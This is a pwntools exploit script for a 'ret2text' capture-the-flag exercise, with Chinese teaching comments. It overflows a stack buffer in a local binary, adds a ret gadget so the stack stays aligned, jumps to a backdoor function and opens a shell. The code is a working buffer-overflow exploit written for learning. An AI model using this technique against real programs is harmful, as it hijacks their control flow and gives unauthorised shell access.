#!/usr/bin/env python3
from pwn import *


context (os='linux',arch='amd64',log_level='debug')
# 这是pwntools的全局设置
# 开启调试日志，看到发送接收的每个字节
context.terminal = ['gnome-terminal', '--', 'sh', '-c']
# 这是在选定vscode开启的终端
p = process('./ret2text')
# 设置目标（本地进程）
# p是程序和脚本之间的管道，后续连接到远程服务器会改成类似这样的语句：
# remote('ip', port)
elf=ELF("./ret2text")
# elf文件，便于获得函数和静态变量的地址


def debug(x=''):
    gdb.attach(p,x)
    pause()
# 后续可以用debug()函数打开gdb窗口，方便调试
# 还可以设置断点，例如debug('b main')是指在main函数处下断点
# 也可以在某一个特定的地址处，如
# debug('b *0x401176')


# 第一步：输入长度，要足够大（比如 100）
p.sendlineafter(b"length of your name:", b"100")
# 有四种函数：send sendline sendafter sendlineafter
# line的意思是会自动输入回车键，而after的意思是有两个参数
# 一个参数是等待输入的提示语句，一个参数是输入的内容

# 第二步：构造 payload
ret_addr = 0x400561          # ret地址
backdoor_addr = 0x4006e6     # 你的后门函数地址
payload = b'A'*24 + p64(ret_addr) + p64(backdoor_addr)
# 分析栈的布局，24个bit，正好到达返回地址处
# 栈对齐：在x86-64架构中，rsp指向的地址总是16的倍数
# 因为各种原因（比较复杂）,rsp变成不是16的倍数，导致程序异常
# 解决路径：像这里的payload语句一样，增加一个p64(ret_addr)
# 为何呢？ret指令的目的是弹出返回地址到rip寄存器中，
# 并将rsp向上移动8个字节
# 在本题的情况中，ret指令的地址被弹出到rip寄存器中，
# 所以接下来仍然执行ret指令，重要的是rsp已经恢复为16的倍数了！

# 发送 payload
p.sendlineafter(b"What's u name?", payload)

# 获得 shell
p.interactive()
